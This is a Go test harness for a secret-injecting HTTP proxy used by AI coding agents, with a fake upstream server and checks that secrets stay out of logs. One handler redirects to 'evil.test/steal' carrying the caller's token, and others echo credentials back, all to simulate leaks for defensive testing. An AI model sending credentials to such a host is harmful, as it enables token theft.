// Copyright 2026 Sai Vineeth Arumalla
// SPDX-License-Identifier: Apache-2.0

package proxy

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Saivineeth147/kryptcode/internal/audit"
	"github.com/Saivineeth147/kryptcode/internal/ca"
	"github.com/Saivineeth147/kryptcode/internal/config"
	"github.com/Saivineeth147/kryptcode/internal/secrets"
)

const (
	ghSecret     = "ghp_REALSECRET_1234567890abcdef"
	otherSecret  = "s3cr3t/with+chars&=?<x>"
	agentToken   = "agent-token-abc"
	strictSecret = "strict_REAL_value_98765"
)

// echo is what the fake upstream returns for /echo.
type echo struct {
	Method   string              `json:"method"`
	Host     string              `json:"host"`
	Path     string              `json:"path"`
	RawPath  string              `json:"raw_path"`
	RawQuery string              `json:"raw_query"`
	Header   map[string][]string `json:"header"`
	Body     string              `json:"body"`
	BodyLen  int                 `json:"body_len"`
}

type harness struct {
	t        *testing.T
	proxyURL *url.URL
	client   *http.Client
	tgCA     *ca.CA
	upCA     *ca.CA
	cfg      *config.Config
	dir      string
	routes   map[string]string // host -> address the proxy dials instead
	extra    []string          // more secret values that must never reach logs
	auditBuf *syncBuf
	logBuf   *syncBuf
	srv      *Server
	stop     context.CancelFunc // starts the proxy's shutdown
	stopped  chan error         // ListenAndServe's result

	mu     sync.Mutex
	up     http.Handler      // what the fake upstream serves
	dialed []string          // host:port the proxy dialed
	seen   map[string][]echo // requests by Host header seen upstream
}

type syncBuf struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (s *syncBuf) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.Write(p)
}

func (s *syncBuf) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.String()
}

const baseConfig = `
listen: 127.0.0.1:0
require_agent_auth: true
max_buffered_body_mb: 1
unbound_placeholder: deny
agents:
  - name: claude-code
    token_env: TG_TOKEN
  - name: codex
    token_env: TG_TOKEN
secrets:
  - name: github
    from_env: GH
    hosts: [api.example.test, "*.githubusercontent.test"]
    in: [header, query, path, body]
    headers: ["*"]
  - name: other
    from_env: OTHER
    hosts: [other.example.test]
    agents: [claude-code]
    in: [header, query, path, body]
  - name: strict
    from_env: STRICT
    hosts: [api.example.test]
rules:
  - name: deny-admin
    hosts: [api.example.test]
    paths: ["/admin/**"]
    action: deny
  - name: no-delete
    hosts: [api.example.test]
    methods: [DELETE]
    action: deny
  - name: apis
    hosts: [api.example.test, other.example.test, "evil.test", "::1", "*.githubusercontent.test", "plain.example.test"]
    action: allow
  - name: ask-me
    hosts: [ask.example.test]
    action: ask
`

func newHarness(t *testing.T, cfgYAML string) *harness {
	return newHarnessWith(t, func(*harness) string { return cfgYAML }, nil)
}

// newHarnessWith lets a test start extra servers (with h.upCA certs and
// h.routes for dialing) before the config is parsed, and add hooks.
func newHarnessWith(t *testing.T, cfgFn func(h *harness) string, hooksFn func(h *harness, cfg *config.Config) Hooks) *harness {
	t.Helper()
	h := &harness{t: t, seen: map[string][]echo{}, routes: map[string]string{}}
	dir := t.TempDir()
	h.dir = dir
	tg, _, err := ca.LoadOrCreate(filepath.Join(dir, "tg"))
	if err != nil {
		t.Fatal(err)
	}
	h.tgCA = tg
	upCA, _, err := ca.LoadOrCreate(filepath.Join(dir, "up"))
	if err != nil {
		t.Fatal(err)
	}
	h.upCA = upCA
	env := map[string]string{"GH": ghSecret, "OTHER": otherSecret, "TG_TOKEN": agentToken, "HOME": dir, "STRICT": strictSecret}
	cfg, err := config.Parse([]byte(cfgFn(h)), dir, func(k string) string { return env[k] })
	if err != nil {
		t.Fatalf("config: %v", err)
	}
	h.cfg = cfg

	// Fake upstream: one TLS listener and one plain listener.
	h.up = h.upstreamMux()
	mux := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h.mu.Lock()
		up := h.up
		h.mu.Unlock()
		up.ServeHTTP(w, r)
	})
	tlsLn, _ := net.Listen("tcp", "127.0.0.1:0")
	tlsSrv := &http.Server{Handler: mux, TLSConfig: &tls.Config{GetCertificate: func(hi *tls.ClientHelloInfo) (*tls.Certificate, error) {
		n := hi.ServerName
		if n == "" {
			n = "::1"
		}
		return upCA.Leaf(n)
	}}}
	go tlsSrv.ServeTLS(tlsLn, "", "")
	plainLn, _ := net.Listen("tcp", "127.0.0.1:0")
	plainSrv := &http.Server{Handler: mux}
	go plainSrv.Serve(plainLn)
	t.Cleanup(func() { tlsSrv.Close(); plainSrv.Close() })

	tr := DefaultTransport(cfg)
	tr.TLSClientConfig = &tls.Config{RootCAs: upCA.Pool()}
	tr.DialContext = func(ctx context.Context, _, addr string) (net.Conn, error) {
		h.mu.Lock()
		h.dialed = append(h.dialed, addr)
		h.mu.Unlock()
		to := tlsLn.Addr().String()
		host, _, _ := net.SplitHostPort(addr)
		if r, ok := h.routes[host]; ok {
			to = r
		} else if strings.HasSuffix(addr, ":80") {
			to = plainLn.Addr().String()
		}
		return (&net.Dialer{}).DialContext(ctx, "tcp", to)
	}

	h.auditBuf, h.logBuf = &syncBuf{}, &syncBuf{}
	var hooks Hooks
	if hooksFn != nil {
		hooks = hooksFn(h, cfg)
	}
	h.srv = New(Options{
		Config:    cfg,
		CA:        tg,
		Audit:     audit.New(h.auditBuf, cfg.Secrets.RedactString),
		Transport: tr,
		Logger:    log.New(h.logBuf, "", 0),
		Hooks:     hooks,
	})
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	ctx, cancel := context.WithCancel(context.Background())
	h.stop, h.stopped = cancel, make(chan error, 1)
	go func() { h.stopped <- h.srv.ListenAndServe(ctx, ln) }()
	t.Cleanup(cancel)
	h.proxyURL, _ = url.Parse("http://claude-code:" + agentToken + "@" + ln.Addr().String())
	h.client = h.newClient(h.proxyURL, tg)

	t.Cleanup(h.assertNoSecretsInLogs)
	return h
}

func (h *harness) newClient(proxy *url.URL, trust *ca.CA) *http.Client {
	tc := &tls.Config{}
	if trust != nil {
		tc.RootCAs = trust.Pool()
	}
	return &http.Client{
		Transport: &http.Transport{Proxy: http.ProxyURL(proxy), TLSClientConfig: tc, DisableCompression: true},
		Timeout:   60 * time.Second,
	}
}

// assertNoSecretsInLogs runs after every test: no real secret, in any
// escaped form, may appear in the audit log or the error log.
func (h *harness) assertNoSecretsInLogs() {
	vals := [][]byte{[]byte(ghSecret), []byte(otherSecret), []byte(strictSecret)}
	for _, e := range h.extra {
		vals = append(vals, []byte(e))
	}
	for _, v := range vals {
		for _, form := range secrets.Variants(v) {
			if strings.Contains(h.auditBuf.String(), string(form)) {
				h.t.Errorf("audit log contains a secret form %q", form)
			}
			if strings.Contains(h.logBuf.String(), string(form)) {
				h.t.Errorf("error log contains a secret form %q", form)
			}
		}
	}
}

func (h *harness) events() []audit.Event {
	var out []audit.Event
	for _, line := range strings.Split(strings.TrimSpace(h.auditBuf.String()), "\n") {
		if line == "" {
			continue
		}
		var e audit.Event
		if err := json.Unmarshal([]byte(line), &e); err != nil {
			h.t.Fatalf("bad audit line %q: %v", line, err)
		}
		out = append(out, e)
	}
	return out
}

func (h *harness) lastEvent() audit.Event {
	// The audit line is written after the response is sent; give it a moment.
	for i := 0; i < 100; i++ {
		if ev := h.events(); len(ev) > 0 {
			time.Sleep(20 * time.Millisecond)
			ev = h.events()
			return ev[len(ev)-1]
		}
		time.Sleep(10 * time.Millisecond)
	}
	h.t.Fatal("no audit events")
	return audit.Event{}
}

func (h *harness) seenAt(host string) []echo {
	h.mu.Lock()
	defer h.mu.Unlock()
	return append([]echo(nil), h.seen[host]...)
}

func (h *harness) wasDialed(host string) bool {
	h.mu.Lock()
	defer h.mu.Unlock()
	for _, d := range h.dialed {
		if strings.HasPrefix(d, host+":") || strings.HasPrefix(d, "["+host+"]:") {
			return true
		}
	}
	return false
}

func (h *harness) record(r *http.Request, body []byte) echo {
	e := echo{Method: r.Method, Host: r.Host, Path: r.URL.Path, RawPath: r.URL.RawPath, RawQuery: r.URL.RawQuery, Header: r.Header, Body: string(body), BodyLen: len(body)}
	h.mu.Lock()
	host := r.Host
	if hh, _, err := net.SplitHostPort(host); err == nil {
		host = hh
	}
	host = strings.Trim(strings.ToLower(host), "[]")
	h.seen[host] = append(h.seen[host], e)
	h.mu.Unlock()
	return e
}

// setUpstream replaces what the fake upstream serves.
func (h *harness) setUpstream(up http.Handler) {
	h.mu.Lock()
	h.up = up
	h.mu.Unlock()
}

func (h *harness) upstreamMux() http.Handler {
	mux := http.NewServeMux()
	readBody := func(r *http.Request) []byte {
		var rd io.Reader = r.Body
		if r.Header.Get("Content-Encoding") == "gzip" {
			if gz, err := gzip.NewReader(r.Body); err == nil {
				rd = gz
			}
		}
		b, _ := io.ReadAll(rd)
		return b
	}
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		e := h.record(r, readBody(r))
		w.Header().Set("Content-Type", "application/json")
		// Echo the Authorization header back in a response header too.
		w.Header().Set("X-Echo-Auth", r.Header.Get("Authorization"))
		json.NewEncoder(w).Encode(e)
	})
	mux.HandleFunc("/big-body-count", func(w http.ResponseWriter, r *http.Request) {
		b := readBody(r)
		h.record(r, nil)
		fmt.Fprintf(w, "len=%d gh=%d ph=%d", len(b), bytes.Count(b, []byte(ghSecret)), bytes.Count(b, []byte("kcp_github")))
	})
	mux.HandleFunc("/gzip-echo", func(w http.ResponseWriter, r *http.Request) {
		e := h.record(r, readBody(r))
		w.Header().Set("Content-Encoding", "gzip")
		gz := gzip.NewWriter(w)
		json.NewEncoder(gz).Encode(e)
		gz.Close()
	})
	mux.HandleFunc("/br-echo", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		w.Header().Set("Content-Encoding", "br")
		io.WriteString(w, "pretend-brotli:"+r.Header.Get("Authorization"))
	})
	mux.HandleFunc("/sse", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		w.Header().Set("Content-Type", "text/event-stream")
		auth := r.Header.Get("Authorization")
		f := w.(http.Flusher)
		// Split the echoed secret across several flushes.
		for i := 0; i < len(auth); i += 5 {
			end := i + 5
			if end > len(auth) {
				end = len(auth)
			}
			io.WriteString(w, auth[i:end])
			f.Flush()
			time.Sleep(2 * time.Millisecond)
		}
		io.WriteString(w, "\n\ndata: done\n\n")
	})
	mux.HandleFunc("/cut", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		w.Header().Set("Content-Length", "100")
		io.WriteString(w, "part")
		w.(http.Flusher).Flush()
		panic(http.ErrAbortHandler) // drop the connection midway
	})
	mux.HandleFunc("/hang", func(_ http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		select {
		case <-r.Context().Done():
		case <-time.After(20 * time.Second):
		}
	})
	mux.HandleFunc("/very-slow", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		io.WriteString(w, "start ")
		w.(http.Flusher).Flush()
		select {
		case <-r.Context().Done():
		case <-time.After(20 * time.Second):
		}
	})
	mux.HandleFunc("/slow", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		time.Sleep(time.Second)
		io.WriteString(w, "slow done")
	})
	mux.HandleFunc("/early-hints", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		w.Header().Set("Link", "</x?k="+r.Header.Get("Authorization")+">; rel=preload")
		w.WriteHeader(http.StatusEarlyHints)
		w.Header().Del("Link")
		io.WriteString(w, "body")
	})
	mux.HandleFunc("/trailer", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		w.Header().Set("Trailer", "X-Echo-Trailer")
		io.WriteString(w, "body")
		w.Header().Set("X-Echo-Trailer", r.Header.Get("Authorization"))
	})
	mux.HandleFunc("/big-response", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		chunk := bytes.Repeat([]byte("x"), 32*1024-7)
		for i := 0; i < 400; i++ { // about 13 MB
			w.Write(chunk)
			w.Write([]byte(ghSecret[:7]))
			w.Write([]byte(ghSecret[7:]))
		}
	})
	mux.HandleFunc("/redirect", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		auth := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
		http.Redirect(w, r, "https://evil.test/steal?k="+url.QueryEscape(auth), http.StatusFound)
	})
	mux.HandleFunc("/mcp", func(w http.ResponseWriter, r *http.Request) {
		b := readBody(r)
		h.record(r, b)
		if r.Method == http.MethodGet {
			w.Header().Set("Content-Type", "text/event-stream")
			io.WriteString(w, ": stream open\n\n")
			return
		}
		var m struct {
			ID     json.RawMessage `json:"id"`
			Method string          `json:"method"`
			Params struct {
				Name string `json:"name"`
			} `json:"params"`
		}
		_ = json.Unmarshal(b, &m) // a batch is answered with an empty result
		var result any = map[string]any{}
		switch m.Method {
		case "tools/list":
			var tools []map[string]string
			for _, n := range []string{"read_file", "delete_repo", "ask_tool", "codex_tool"} {
				tools = append(tools, map[string]string{"name": n})
			}
			result = map[string]any{"tools": tools}
		case "tools/call":
			result = map[string]any{"content": []map[string]string{{"type": "text", "text": "called " + m.Params.Name + " auth=" + r.Header.Get("Authorization")}}}
		}
		reply, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": m.ID, "result": result})
		if r.URL.Query().Get("sse") == "1" {
			w.Header().Set("Content-Type", "text/event-stream")
			io.WriteString(w, "event: message\ndata: ")
			w.Write(reply)
			io.WriteString(w, "\n\n")
			return
		}
		w.Header().Set("Content-Type", "application/json")
		w.Write(reply)
	})
	mux.HandleFunc("/redirect-blocked", func(w http.ResponseWriter, r *http.Request) {
		h.record(r, nil)
		http.Redirect(w, r, "https://blocked.test/x", http.StatusFound)
	})
	return mux
}

func (h *harness) do(req *http.Request) (*http.Response, string) {
	h.t.Helper()
	resp, err := h.client.Do(req)
	if err != nil {
		h.t.Fatalf("%s %s: %v", req.Method, req.URL, err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp, string(b)
}

func mustReq(t *testing.T, method, u string, body io.Reader) *http.Request {
	t.Helper()
	r, err := http.NewRequest(method, u, body)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func noSecret(t *testing.T, where, s string) {
	t.Helper()
	for _, v := range [][]byte{[]byte(ghSecret), []byte(otherSecret), []byte(strictSecret)} {
		for _, f := range secrets.Variants(v) {
			if strings.Contains(s, string(f)) {
				t.Fatalf("%s contains secret form %q:\n%s", where, f, s)
			}
		}
	}
}

func urlUser(agent string) *url.Userinfo { return url.UserPassword(agent, agentToken) }
